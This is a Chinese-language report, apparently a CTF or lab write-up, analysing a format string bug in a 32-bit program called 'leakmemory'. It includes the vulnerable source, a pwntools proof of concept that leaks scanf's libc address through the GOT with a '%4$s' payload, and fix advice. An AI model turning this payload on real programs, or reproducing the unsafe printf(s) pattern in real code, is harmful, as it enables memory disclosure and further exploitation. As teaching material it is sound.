# leakmemory 格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | leakmemory |
| 架构 | i386 (32位) |
| 漏洞类型 | 格式化字符串漏洞 - 内存泄露 |
| 安全保护 | Partial RELRO, No Canary, NX, No PIE |
| 危害等级 | 中等 |
| 利用难度 | 简单 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序使用scanf读取用户输入，然后直接传递给`printf`函数。可以利用格式化字符串泄露GOT表中的libc函数地址。

### 2.2 源代码分析

```c
#include <stdio.h>
int main() {
  char s[100];
  int a = 1, b = 0x22222222, c = -1;
  scanf("%s", s);
  printf("%08x.%08x.%08x.%s\n", a, b, c, s);
  printf(s);  // 漏洞点
  return 0;
}
```

### 2.3 漏洞成因

程序未对用户输入进行过滤，直接将其作为`printf`的格式字符串参数。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

## 4. 漏洞利用分析

### 4.1 利用策略

1. **获取GOT地址**: 使用pwntools获取scanf@got地址
2. **构造payload**: `p32(got_addr) + '%4$s'`
3. **发送payload**: 触发泄露
4. **解析地址**: 从输出中提取libc地址

### 4.2 关键偏移

| 偏移 | 内容 | 用途 |
|------|------|------|
| 4 | 格式化字符串 | 泄露任意地址 |

### 4.3 Payload结构

```
+------------------+ <- 低地址
| scanf@got (4B)   | <- %4$s的参数
+------------------+
| '%4$s'           | <- 格式化字符串
+------------------+ <- 高地址
```

## 5. 漏洞验证

### 5.1 PoC

```python
# 获取GOT地址
scanf_got = elf.got['__isoc99_scanf']

# 构造payload
payload = p32(scanf_got) + '%4$s'

# 发送payload
sh.sendline(payload)

# 解析泄露的地址
sh.recvuntil('%4$s\n')
leaked = sh.recv(8)
scanf_addr = u32(leaked[4:8])
```

### 5.2 预期结果

成功泄露scanf函数的libc地址。

## 6. 32位程序格式化字符串

### 6.1 偏移计算

在32位程序中，格式化字符串通常从偏移4-7开始。本程序偏移为4。

### 6.2 地址放置

地址放在payload开头，作为`%s`的参数。`%s`会读取该地址指向的字符串。

## 7. 影响范围

- 可以泄露任意内存地址内容
- 可以泄露GOT表获取libc地址
- 为进一步利用提供基础

## 8. 修复建议

### 8.1 代码修复

```c
// 修复前
printf(s);

// 修复后
printf("%s", s);
```

### 8.2 编译选项

```bash
# 启用Full RELRO
gcc -Wl,-z,relro,-z,now -o leakmemory leakmemory.c
```

## 9. 参考资料

- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
- [Format String Attack - OWASP](https://owasp.org/www-community/attacks/Format_string_attack)
